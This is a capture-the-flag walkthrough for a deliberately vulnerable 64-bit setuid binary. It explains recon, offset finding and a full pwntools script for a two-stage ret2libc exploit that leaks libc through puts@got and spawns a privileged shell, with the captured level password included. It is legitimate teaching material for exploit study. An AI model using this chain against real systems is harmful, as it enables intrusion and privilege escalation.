# OverRide - level02 (finn) Walkthrough

> 64-bit stack buffer overflow (`gets`) → **2-stage ret2libc** (leak libc, then `system("/bin/sh")`)
> **Result (level03 password): `t2k26doin8ab2t66bppvu8ql4vwarcq7`**

This write-up explains the *why* behind each step. level02 differs from level01 in one key way:
**the binary gives us no address leak of its own**, so we have to *build* the leak ourselves.

---

## 0. Goal

`finn` is a **setuid binary** owned by `flag02`:

```bash
$ ls -l ~/finn
-rwsr-x--- 1 flag02 level02 11808 ... finn      # the 's' = setuid
```

If we hijack its control flow to **spawn `/bin/sh`**, that shell runs as `flag02` and can read
`/home/flag02/.pass` (the next level's password), which only `flag02` can read.

```
$ cat /home/flag02/.pass
t2k26doin8ab2t66bppvu8ql4vwarcq7
```

One subtlety that makes this clean: `main()` begins with

```c
setreuid(geteuid(), geteuid());
```

so the **real** uid is raised to the **effective** uid (`flag02`) *before* anything else. A shell
spawned later therefore runs fully as `flag02` (not a half-dropped-privilege shell).

---

## 1. Recon

### 1-1. File type & protections

```bash
$ file ./finn
finn: setuid ELF 64-bit LSB executable, x86-64, dynamically linked, ... stripped

$ checksec ./finn      # (via pwntools ELF)
    PIE:     False        # NOT PIE  -> code/PLT/GOT live at FIXED addresses (0x40xxxx)
    CANARY:  False        # no canary -> overflow runs straight to the return address
    NX:      True         # stack not executable -> no shellcode; reuse code (ROP / ret2libc)
    RELRO:   None         # GOT is writable (not needed here, but noted)
```

The single most important line is **`PIE: False`**. Unlike level01 (which was PIE and had to leak
a *binary* address), here every address inside the binary — the PLT stubs, the GOT, the gadget,
`main` — is a constant. That is what lets us build a leak without the program handing us one.

### 1-2. Source essentials (`finn.c`)

```c
#define INPUT_SIZE 96

static void handle_transaction(void) {
    char request[INPUT_SIZE];      // 96-byte stack buffer
    list_items();
    printf("[FINN] Request: ");
    fflush(stdout);
    gets(request);                 // ★ unbounded read -> stack buffer overflow
    if (strncmp(request, "BUY:", 4) == 0)   { ... }
    else if (strncmp(request, "INFO:", 5) == 0) { ... }
    else   printf("[FINN] Unknown request.\n");   // our 'AAAA...' lands here
}

int main(void) {
    setreuid(geteuid(), geteuid());            // real uid := flag02
    init_stash(); print_banner();
    handle_transaction();
    return 0;
}
```

And a gift planted in the source — a ready-made gadget:

```c
__asm__(
    "_finn_gadgets:\n"
    "    pop %rdi\n"       //  <- controls the 1st argument register
    "    pop %rsi\n"
    "    pop %rdx\n"
    "    ret\n");
```

Two things matter:

1. **`gets(request)`** — reads until newline with no length check → overflow the 96-byte buffer
   and overwrite the saved return address.
2. **`_finn_gadgets`** — a `pop rdi ; pop rsi ; pop rdx ; ret` gadget is handed to us. On x86-64
   the first function argument goes in **RDI**, so this is exactly what a ret2libc call needs
   (we just feed dummy values for rsi/rdx).

---

## 2. Strategy: why **two** stages?

**NX** rules out shellcode, so we do **ret2libc**: reuse libc's own `system()` and `"/bin/sh"`
string. But `system` lives in libc, and **libc is still ASLR-randomized** even though the binary
is not. So we need libc's runtime base — and the program never prints it.

So we make our own leak, in two shots, reusing the binary's fixed addresses:

```
Stage 1 (leak):   overflow -> puts(puts@got) -> prints the real libc address of puts
                              -> return into main() so it asks us for input again
Stage 2 (pwn):    overflow -> system("/bin/sh")   (now that we know libc base)
```

- `puts@plt` (`0x4010e4`) and `puts@got` (`0x403508`) are **fixed** (non-PIE), so stage 1 needs
  no prior knowledge.
- Calling `puts(puts@got)` prints the value *stored in* the GOT entry = the resolved runtime
  address of `puts` inside libc.
- Returning to **`main`** (`0x40123a`) restarts the menu → a second `gets` → stage 2.

```
libc_base = leaked_puts - libc.symbols['puts']
system    = libc_base + offset(system)
/bin/sh   = libc_base + offset("/bin/sh")
```

---

## 3. Finding the offset

Buffer-to-return-address distance — **measure, don't guess**. Two independent ways agree:

### 3-1. Cyclic + core dump (the `offset.py` helper on the box)

```python
p.sendline(cyclic(300, n=8))
core = p.corefile
cyclic_find(core.fault_addr, n=8)   # -> 136
```

### 3-2. Reading the frame directly (disassembly of `main`)

```asm
40123e: push r13 ; push r12 ; push rbp ; push rbx   ; 4 saved regs = 32 bytes
401244: sub  $0x68, %rsp                            ; 0x68 = 104 bytes of locals
...
40134b: mov %rsp,%rbx ; mov %rbx,%rdi ; call gets   ; request buffer == %rsp (top of frame)
...
40143e: add $0x68,%rsp ; pop rbx ; pop rbp ; pop r12 ; pop r13 ; ret
```

From the buffer (at `rsp`): `0x68` (104) locals + 4×8 saved registers (32) = **136 bytes** to the
saved RIP.

→ **OFFSET = 136**

---

## 4. Key fixed addresses

```
0x401236   pop rdi ; pop rsi ; pop rdx ; ret   (_finn_gadgets)
0x401239   ret                                 (lone ret, for stack alignment)
0x40123a   main entry (endbr64)                (re-enter for stage 2)
0x4010e4   puts@plt
0x403508   puts@got
```

(Find the gadget by searching the binary for the bytes `5f 5e 5a c3`.)

---

## 5. The exploit

```python
OFFSET, POP3, RET, MAIN = 136, 0x401236, 0x401239, 0x40123a
PUTS_PLT, PUTS_GOT = elf.plt['puts'], elf.got['puts']

p = process('/home/level02/finn')        # <-- the REAL setuid binary (see pitfall below)

# --- stage 1: leak puts@libc, return to main ---
s1  = b'A'*OFFSET
s1 += p64(POP3) + p64(PUTS_GOT) + p64(0) + p64(0)   # rdi = puts@got (rsi/rdx = junk)
s1 += p64(PUTS_PLT)                                 # puts(puts@got)
s1 += p64(MAIN)                                     # back to main
p.recvuntil(b'Request: '); p.sendline(s1)

p.recvuntil(b'Unknown request.\n')                  # printed BEFORE our leak -> consume it
leak = u64(p.recvline().strip().ljust(8, b'\x00'))
libc.address = leak - libc.sym['puts']
system, binsh = libc.sym['system'], next(libc.search(b'/bin/sh\x00'))

# --- stage 2: system("/bin/sh") ---
s2  = b'A'*OFFSET
s2 += p64(RET)                                      # 16-byte align for movaps in system()
s2 += p64(POP3) + p64(binsh) + p64(0) + p64(0)      # rdi = "/bin/sh"
s2 += p64(system)
p.recvuntil(b'Request: '); p.sendline(s2)

p.sendline(b'cat /home/flag02/.pass'); p.interactive()
```

Two details worth calling out:

- **The `Unknown request.` line.** Because our padding is `AAAA...` (not `BUY:`/`INFO:`), the
  function prints `[FINN] Unknown request.` *first*, and only then returns and fires the ROP
  chain that emits the leak. If you read the leak line without consuming that line first, `u64`
  blows up on the wrong bytes.
- **The alignment `ret` in stage 2.** 64-bit `system` uses `movaps`, which faults if RSP is not
  16-byte aligned. One extra `ret` nudges RSP by 8 to fix it.

---

## 6. ⚠️ The pitfall that costs an hour: run the REAL binary

`process('./finn')` must point at the **original setuid file** (`/home/level02/finn`).
If you `cp ~/finn /tmp/finn` and run the copy, the copy is **owned by level02 and has no s-bit**,
so `setreuid(geteuid(),geteuid())` is a no-op and you get a **level02** shell — the exploit
"works" but escalates nothing:

```
uid=1003(level02) ...        # <- wrong: ran a copy
uid=1014(flag02)  ...        # <- right: ran /home/level02/finn
```

---

## 7. Result

```
$ python3 exploit.py
[+] puts@libc = 0x7d3b1dc87cc0
[+] libc base = 0x7d3b1dc00000
[+] system    = 0x7d3b1dc58750
[+] /bin/sh   = 0x7d3b1ddcc42f
uid=1014(flag02) gid=1005(level02) groups=1005(level02),1001(levelgroup)
FLAG02:
t2k26doin8ab2t66bppvu8ql4vwarcq7
```

**level03 password: `t2k26doin8ab2t66bppvu8ql4vwarcq7`**  (verified: logs in as `level03`).

---

## 8. One-line summary (for review)

```
gets stack overflow (offset 136, non-PIE)
  └─ stage 1: puts(puts@got) -> leak puts@libc -> return to main (ASLR bypass, self-made leak)
      └─ libc_base = leak - sym(puts)
          └─ stage 2: pop rdi = "/bin/sh"; call system("/bin/sh")
              └─ setreuid in main() => shell is flag02
                  └─ read /home/flag02/.pass
```

**Takeaways**
- non-PIE ⇒ PLT/GOT/gadgets are fixed ⇒ you can *build* a libc leak with `puts(puts@got)` and no help from the program.
- Return into `main` to get a second input and turn one bug into a 2-stage chain.
- 64-bit ⇒ 1st arg in RDI ⇒ use the planted `pop rdi; pop rsi; pop rdx; ret`.
- 16-byte stack alignment (`ret`) before `system` (`movaps`).
- Always exploit the **real setuid binary**, never a copy.
